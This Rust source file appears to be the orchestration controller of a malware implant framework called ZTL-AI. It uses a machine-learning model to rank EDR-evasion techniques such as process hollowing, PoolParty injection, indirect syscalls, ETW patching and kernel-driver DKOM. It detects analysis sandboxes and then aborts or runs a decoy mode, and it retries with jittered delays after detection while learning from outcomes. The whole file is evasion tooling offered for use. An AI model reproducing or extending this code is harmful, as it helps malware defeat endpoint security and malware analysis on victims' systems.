//! AI Evasion Controller — ZTL-AI main orchestrator
//!
//! Execution flow:
//!   1. probe()   — collect 52 environment features
//!   2. decide()  — GBDT inference → 7 decisions
//!   3. [kernel]  — query driver capabilities, apply score adjustments
//!   4. execute() — run primary module (kernel-assisted if available)
//!   5. DETECTED  → wait → re-probe → try fallback → record outcome
//!   6. record()  → update outcome store (online learning)

use crate::features::{self, vector::EnvironmentFeatures};
use crate::ai::{self, decisions::*, feedback::{Outcome, OutcomeRecord, OutcomeStore}};
use crate::agent::driver::{KernelDriver, DriverCapabilities};
use std::time::Duration;

/// The main AI controller — create one at startup, call `execute_evasion_sequence()`.
pub struct AIController {
    env:         EnvironmentFeatures,
    decision:    AIDecision,
    outcomes:    OutcomeStore,
    store_key:   [u8; 32],
    /// Kernel driver interface (always present; capabilities reflect what's loaded)
    pub driver:  KernelDriver,
}

impl AIController {
    /// Initialize: probe environment, run AI inference, load outcome history.
    /// Automatically queries the kernel driver and adjusts scores accordingly.
    ///
    /// `license_key_bytes`: 32 bytes derived from the operator's license ID.
    pub fn init(license_key_bytes: [u8; 32]) -> Self {
        log::info!("[controller] initialising ZTL-AI...");

        // Step 1: Collect all 52 environment features
        let env = features::collect_all();

        // Step 2: Load outcome history (online learning store)
        let outcomes = OutcomeStore::open(license_key_bytes);

        // Step 3: Run GBDT inference → 7 decisions
        let mut decision = ai::make_decision(&env, &outcomes);

        // Step 4: Query kernel driver, apply score adjustments
        let driver = KernelDriver::init();
        if driver.caps.loaded {
            Self::apply_driver_score_adjustments(&mut decision, &driver.caps);
            // Apply all driver protections immediately at startup
            driver.apply_all(env.edr_vendor);
        }

        log::info!(
            "[controller] ready — sandbox={:?} primary_evasion={} kernel_loaded={}",
            decision.sandbox_response,
            decision.evasion_ranking.first().map(|r| r.0.name()).unwrap_or("none"),
            driver.caps.loaded,
        );

        Self { env, decision, outcomes, store_key: license_key_bytes, driver }
    }

    /// Re-probe the environment and re-run inference.
    /// Call this after a module failure — EDR state may have changed.
    pub fn re_probe(&mut self) {
        log::debug!("[controller] re-probing environment...");
        self.env = features::collect_all();
        self.decision = ai::make_decision(&self.env, &self.outcomes);
        if self.driver.caps.loaded {
            Self::apply_driver_score_adjustments(&mut self.decision, &self.driver.caps);
        }
    }

    /// Get the current AI decision (read-only view).
    pub fn decision(&self) -> &AIDecision { &self.decision }

    /// Get the current environment snapshot.
    pub fn environment(&self) -> &EnvironmentFeatures { &self.env }

    /// Get the driver capabilities.
    pub fn driver_caps(&self) -> &DriverCapabilities { &self.driver.caps }

    /// Execute the AI-selected evasion sequence.
    ///
    /// Tries ranked modules in order. On detection:
    ///   1. Record failure → online learning adjusts future scores
    ///   2. Wait (jittered) — avoids EDR correlation
    ///   3. Re-probe (EDR might have changed state)
    ///   4. Try next ranked module
    ///
    /// Returns Ok(module_used) on first success, Err if all modules exhausted.
    pub async fn execute_evasion_sequence(
        &mut self,
        executor: &impl ModuleExecutor,
    ) -> Result<EvasionModule, AIError> {
        // Gate on sandbox response
        match self.decision.sandbox_response {
            SandboxResponse::SelfDestructClean => {
                log::warn!("[controller] sandbox probability >80% — aborting");
                return Err(AIError::SandboxDetected);
            }
            SandboxResponse::MimicLegitimate => {
                log::warn!("[controller] sandbox probability 55-80% — running mimic-only");
                executor.execute_mimic_mode().await;
                return Err(AIError::SandboxDetected);
            }
            _ => {}
        }

        let modules: Vec<(EvasionModule, f32)> = self.decision.evasion_ranking.clone();
        let env_fp = self.env.fingerprint();

        for (module, detection_prob) in &modules {
            // Safety gate: skip if AI says > abort_threshold risk
            if *detection_prob > self.decision.abort_threshold {
                log::debug!(
                    "[controller] {} p={:.2} > abort={:.2}, skipping all remaining",
                    module.name(), detection_prob, self.decision.abort_threshold
                );
                break;
            }

            log::info!(
                "[controller] trying {} (p_detect={:.2}, driver={})",
                module.name(), detection_prob, self.driver.caps.loaded
            );

            // Execute with kernel assistance if available
            let result = if self.driver.caps.loaded {
                executor.execute_with_kernel(*module, &self.env, &self.driver).await
            } else {
                executor.execute(*module, &self.env).await
            };

            match result {
                ExecutionResult::Success => {
                    self.record_outcome(*module, Outcome::Success, env_fp);
                    log::info!("[controller] ✓ {} succeeded", module.name());
                    return Ok(*module);
                }
                ExecutionResult::Detected => {
                    self.record_outcome(*module, Outcome::Detected, env_fp);
                    log::warn!("[controller] ✗ {} DETECTED — waiting and re-probing", module.name());
                    self.wait_and_relearn().await;
                }
                ExecutionResult::Timeout => {
                    self.record_outcome(*module, Outcome::Timeout, env_fp);
                    log::warn!("[controller] ✗ {} timed out", module.name());
                    self.wait_and_relearn().await;
                }
                ExecutionResult::Error(e) => {
                    self.record_outcome(*module, Outcome::Error, env_fp);
                    log::error!("[controller] {} error: {}", module.name(), e);
                    // Don't re-probe on error — it's a code problem, not EDR
                }
            }
        }

        Err(AIError::AllModulesExhausted)
    }

    // ── Private helpers ───────────────────────────────────────────────────────

    fn record_outcome(&mut self, module: EvasionModule, outcome: Outcome, env_fp: u64) {
        let record = OutcomeRecord::new(
            env_fp,
            module as u8,
            0, // module_type: 0 = evasion
            self.env.edr_vendor,
            self.env.os_type,
            outcome,
        );
        self.outcomes.record(record);
    }

    /// Adjust detection probabilities downward based on what the kernel driver provides.
    /// Called after every GBDT inference when driver is loaded.
    fn apply_driver_score_adjustments(decision: &mut AIDecision, caps: &DriverCapabilities) {
        let reduction = caps.detection_reduction();
        if reduction <= 0.0 { return; }

        log::debug!("[controller] kernel-driver score reduction: -{:.2}", reduction);

        // Lower detection_prob for every module — driver protections help all of them
        for (_, prob) in &mut decision.evasion_ranking {
            *prob = (*prob - reduction).max(0.01);
        }

        // Modules that specifically benefit from kernel capabilities get extra boost
        for (module, prob) in &mut decision.evasion_ranking {
            let extra: f32 = match module {
                // DKOM hides the process — makes all persistence safer
                EvasionModule::TimingEvasion | EvasionModule::SleepObfuscation
                    if caps.dkom_available => 0.08,
                // ETW patch removes the logging channel ghost_stack relies on
                EvasionModule::GhostStack | EvasionModule::MemoryOnlyExec
                    if caps.etw_patch_available => 0.10,
                // EDR intercept breaks the notification chain these use
                EvasionModule::ProcessHollow | EvasionModule::PoolParty
                    if caps.edr_intercept => 0.12,
                // Syscall unhooking is most beneficial for indirect syscall
                EvasionModule::IndirectSyscall
                    if caps.syscall_unhook => 0.15,
                _ => 0.0,
            };
            *prob = (*prob - extra).max(0.01);
        }

        // Re-sort after adjustment (lowest detection_prob = best = first)
        decision.evasion_ranking.sort_by(|a, b| a.1.partial_cmp(&b.1).unwrap());
    }

    /// Wait with jitter, then re-probe environment.
    async fn wait_and_relearn(&mut self) {
        use rand::Rng;
        let wait_ms: u64 = rand::thread_rng().gen_range(3_000..12_000);
        log::debug!("[controller] waiting {}ms before re-probe", wait_ms);
        tokio::time::sleep(Duration::from_millis(wait_ms)).await;
        self.re_probe();
    }
}

// ── Traits for executor injection ─────────────────────────────────────────────

/// Result of executing one evasion module
pub enum ExecutionResult {
    Success,
    Detected,
    Timeout,
    Error(String),
}

/// Trait that ZTL-Max implements — maps EvasionModule enum to actual module code
#[async_trait::async_trait]
pub trait ModuleExecutor: Send + Sync {
    /// Execute module in userland mode (no kernel driver)
    async fn execute(&self, module: EvasionModule, env: &EnvironmentFeatures) -> ExecutionResult;

    /// Execute module with kernel driver assistance.
    /// Default: falls back to userland execute() — override in ZTL-Max.
    async fn execute_with_kernel(
        &self,
        module: EvasionModule,
        env: &EnvironmentFeatures,
        driver: &KernelDriver,
    ) -> ExecutionResult {
        // Default: ignore driver, use userland execution
        // ZTL-Max overrides this to use kernel-assisted variants
        let _ = driver;
        self.execute(module, env).await
    }

    /// Mimic mode: behave like a legitimate application (no C2, no evasion).
    async fn execute_mimic_mode(&self);
}

// ── Error types ───────────────────────────────────────────────────────────────

#[derive(Debug)]
pub enum AIError {
    SandboxDetected,
    AllModulesExhausted,
}

impl std::fmt::Display for AIError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::SandboxDetected     => write!(f, "sandbox/analysis environment detected"),
            Self::AllModulesExhausted => write!(f, "all evasion modules exhausted"),
        }
    }
}
